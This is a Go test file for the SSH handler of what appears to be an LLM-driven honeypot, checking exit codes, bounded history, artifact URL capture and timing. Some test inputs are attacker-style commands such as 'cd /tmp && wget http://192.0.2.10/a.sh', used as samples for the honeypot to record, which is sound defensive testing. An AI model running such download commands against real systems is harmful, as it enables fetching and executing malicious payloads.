package SSH

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"regexp"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/gliderlabs/ssh"
	"github.com/harperaa/gideon/v3/internal/historystore"
	"github.com/harperaa/gideon/v3/internal/parser"
	"github.com/harperaa/gideon/v3/internal/plugins"
	"github.com/harperaa/gideon/v3/internal/shell/shelltest"
	"github.com/harperaa/gideon/v3/internal/tracer"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// statusSession remembers the exit status. Its client is gone when done is
// closed.
type statusSession struct {
	mockSession
	statuses []int
	terminal bool
	done     chan struct{}
}

type endingContext struct {
	mockContext
	done chan struct{}
}

func (c *endingContext) Done() <-chan struct{} { return c.done }

func (s *statusSession) Exit(code int) error {
	s.statuses = append(s.statuses, code)
	return nil
}

func (s *statusSession) Context() ssh.Context {
	return &endingContext{mockContext: mockContext{user: s.user}, done: s.done}
}

func (s *statusSession) Pty() (ssh.Pty, <-chan ssh.Window, bool) {
	return ssh.Pty{}, nil, s.terminal
}

// refusingShell is a service whose model refuses everything. regex is its only
// rule.
func refusingShell(t *testing.T, regex string) (parser.GideonServiceConfiguration, *atomic.Int32) {
	t.Helper()
	return shellWith(t, regex, shelltest.Refusals()[0])
}

// shellWith is a service whose model always gives the same reply.
func shellWith(t *testing.T, regex, reply string) (parser.GideonServiceConfiguration, *atomic.Int32) {
	t.Helper()
	calls := &atomic.Int32{}
	model := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		calls.Add(1)
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(plugins.Response{Message: plugins.Message{Role: "assistant", Content: reply}})
	}))
	t.Cleanup(model.Close)
	return parser.GideonServiceConfiguration{
		Protocol: "ssh", Address: "127.0.0.1:2222", ServerName: "web01",
		Commands: []parser.Command{{Regex: regexp.MustCompile(regex), Plugin: plugins.LLMPluginName, Name: "model"}},
		Plugin:   parser.Plugin{LLMProvider: "ollama", LLMModel: "synthetic", Host: model.URL + "/api/chat"},
	}, calls
}

func TestRawCommand_ExitStatus(t *testing.T) {
	svc, calls := refusingShell(t, "^(.+)$")
	for command, status := range map[string]int{"whoami": 0, "cd /tmp": 0, "false": 1, "ls /data": 2, "unknown": 127, "ps aux": 126, "exit 7": 7} {
		sess := &statusSession{mockSession: mockSession{rawCmd: command, user: "admin"}}
		handleSession(sess, svc, &mockTracer{}, historystore.NewHistoryStore(), nil, nil)
		assert.Equal(t, []int{status}, sess.statuses, command)
	}
	assert.EqualValues(t, 2, calls.Load())

	// A terminal has one stream for both.
	sess := &statusSession{mockSession: mockSession{rawCmd: "ls /data", user: "admin"}, terminal: true}
	handleSession(sess, svc, &mockTracer{}, historystore.NewHistoryStore(), nil, nil)
	assert.Equal(t, "ls: cannot access '/data': No such file or directory\n", string(sess.writeBuf))
	assert.Empty(t, sess.errBuf.String())

	static := parser.GideonServiceConfiguration{Commands: []parser.Command{{Regex: regexp.MustCompile("^x$"), Handler: "bash: x: command not found"}}}
	sess = &statusSession{mockSession: mockSession{rawCmd: "x"}}
	handleSession(sess, static, &mockTracer{}, historystore.NewHistoryStore(), nil, nil)
	assert.Empty(t, sess.statuses, "a service without the model stays as it was")
	assert.Equal(t, "bash: x: command not found\n", string(sess.writeBuf))
}

// A single command that no rule matches gets no terminal from an LLM shell.
func TestRawCommand_WithoutRule(t *testing.T) {
	svc, calls := refusingShell(t, "^ls$")
	tr := &lockedTracer{}
	capture, _ := newCapture(t, tr)
	for command, status := range map[string]int{"unknown": 127, "ps aux": 254, "wget -q " + shelltest.URL: 0} {
		before, _ := tr.split()
		sess := &statusSession{mockSession: mockSession{rawCmd: command, user: "root"}}
		handleSession(sess, svc, tr, historystore.NewHistoryStore(), capture, nil)
		assert.Equal(t, []int{status}, sess.statuses, command)
		assert.Empty(t, sess.writeBuf, "neither a prompt nor an output")
		events, _ := tr.split()
		require.Len(t, events, len(before)+1, command)
		event := events[len(before)]
		assert.Equal(t, "SSH Raw Command", event.Msg)
		assert.Equal(t, "not_found", event.Handler)
		assert.Equal(t, command, event.Command)
		if status == 0 {
			assert.Equal(t, []string{shelltest.URL}, event.ArtifactURLs)
		}
	}
	assert.Zero(t, calls.Load())
}

// However long the history is, the model gets a small part of it. All of it stays
// in the store.
func TestHistory_Bounded(t *testing.T) {
	requests := make(chan []plugins.Message, 8)
	model := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var request plugins.Request
		_ = json.NewDecoder(r.Body).Decode(&request)
		requests <- request.Messages
		_ = json.NewEncoder(w).Encode(plugins.Response{Message: plugins.Message{Role: "assistant", Content: "model-answer"}})
	}))
	defer model.Close()
	svc, _ := shellWith(t, "^(.+)$", "")
	svc.Plugin.Host = model.URL + "/api/chat"

	const key, entries = "SSH10.0.0.1 root", 9000
	for _, tt := range []struct {
		session *statusSession
		want    string
		added   int
	}{
		{&statusSession{mockSession: mockSession{user: "root", rawCmd: "ls -la"}}, "ls -la", 2},
		{&statusSession{mockSession: mockSession{user: "root", readBuf: []byte("cd /tmp && wget http://192.0.2.10/a.sh\rls -la\rexit\r")}}, "cd /tmp\nls -la", 4},
	} {
		store := historystore.NewHistoryStore()
		for i := range entries / 2 {
			command := fmt.Sprintf("wget http://192.0.2.10/%d http://192.0.2.11/%d http://192.0.2.12/%d", i, i, i)
			if i%2 == 0 {
				command = "echo " + strings.Repeat("long ", 500)
			}
			store.Append(key, plugins.Message{Role: "user", Content: command}, plugins.Message{Role: "assistant", Content: "done"})
		}
		started := time.Now()
		handleSession(tt.session, svc, &mockTracer{}, store, nil, nil)
		assert.Less(t, time.Since(started), 15*time.Second)
		require.Len(t, requests, 1)
		got, size := <-requests, 0
		for _, m := range got[1:] {
			size += len(m.Content)
			assert.NotContains(t, m.Content, "wget")
			assert.NotContains(t, m.Content, "192.0.2.")
		}
		assert.LessOrEqual(t, len(got), 104, "with the start of the conversation and the command")
		assert.LessOrEqual(t, size, 65<<10)
		assert.Equal(t, tt.want, got[len(got)-1].Content)
		assert.Len(t, store.Query(key), entries+tt.added)
	}
}

// The URLs of a chain are recorded as before.
func TestRawCommand_ChainURLs(t *testing.T) {
	svc, _ := refusingShell(t, "^(.+)$")
	tr := &lockedTracer{}
	capture, _ := newCapture(t, tr)
	sess := &statusSession{mockSession: mockSession{rawCmd: shelltest.Download, user: "admin"}}
	handleSession(sess, svc, tr, historystore.NewHistoryStore(), capture, nil)
	events, _ := tr.split()
	require.Len(t, events, 1)
	assert.Equal(t, []string{shelltest.URL}, events[0].ArtifactURLs)
	assert.Equal(t, shelltest.Download, events[0].Command)
	assert.Equal(t, tracer.ReplyStatic, events[0].ReplySource)
}

// The wait ends with the connection, and the command is still recorded.
func TestPause_ClientLeaves(t *testing.T) {
	svc, _ := refusingShell(t, "^(.+)$")
	done := make(chan struct{})
	close(done)
	started := time.Now()

	mt := &mockTracer{}
	single := &statusSession{mockSession: mockSession{rawCmd: "sleep 5", user: "root"}, done: done}
	handleSession(single, svc, mt, historystore.NewHistoryStore(), nil, nil)
	require.Len(t, mt.events, 1)
	assert.Equal(t, "sleep 5", mt.events[0].Command)

	mt = &mockTracer{}
	sess := &statusSession{mockSession: mockSession{user: "root", readBuf: []byte("sleep 5\rexit\r")}, done: done}
	handleSession(sess, svc, mt, historystore.NewHistoryStore(), nil, nil)
	require.Len(t, mt.events, 3)
	assert.Equal(t, "sleep 5", mt.events[1].Command)
	assert.Less(t, time.Since(started), 3*time.Second)
}

// goneContext is that of a client that left before the reply.
type goneContext struct{ endingContext }

func (c *goneContext) Err() error { return context.Canceled }

type goneSession struct{ statusSession }

func (s *goneSession) Context() ssh.Context {
	return &goneContext{endingContext{mockContext: mockContext{user: s.user}, done: s.done}}
}

// The event has the reply of the model, also when nobody waits for it.
func TestReply_ClientLeft(t *testing.T) {
	svc, calls := shellWith(t, "^(.+)$", "model-answer")
	done := make(chan struct{})
	close(done)
	for i, session := range []*goneSession{
		{statusSession{mockSession: mockSession{rawCmd: "ls /srv/one", user: "root"}, done: done}},
		{statusSession{mockSession: mockSession{user: "root", readBuf: []byte("ls /srv/two\rexit\r")}, done: done}},
	} {
		mt := &mockTracer{}
		handleSession(session, svc, mt, historystore.NewHistoryStore(), nil, nil)
		require.Greater(t, len(mt.events), i)
		event := mt.events[i] // a terminal has an event for its start
		assert.Equal(t, "model-answer", event.CommandOutput)
		assert.Equal(t, tracer.ReplyModel, event.ReplySource)
		assert.EqualValues(t, i+1, calls.Load())
	}
}

// The wait is ours. It must not count as a pause of the client.
func TestPause_NotCounted(t *testing.T) {
	svc, _ := refusingShell(t, "^(.+)$")
	var waited []time.Duration
	original := pause
	defer func() { pause = original }()
	pause = func(_ context.Context, delay time.Duration) { waited = append(waited, delay) }
	mt := &mockTracer{}
	sess := &mockSession{user: "root", readBuf: []byte("wget -q " + shelltest.URL + "\rwhoami\rexit\r")}
	handleSession(sess, svc, mt, historystore.NewHistoryStore(), nil, nil)
	require.Len(t, waited, 1, "only the download takes time")
	assert.Positive(t, waited[0])
	assert.LessOrEqual(t, waited[0], 6*time.Second)
	require.Len(t, mt.events, 4)
	assert.False(t, mt.events[1].ReceivedAt.IsZero(), "from before the wait")
}
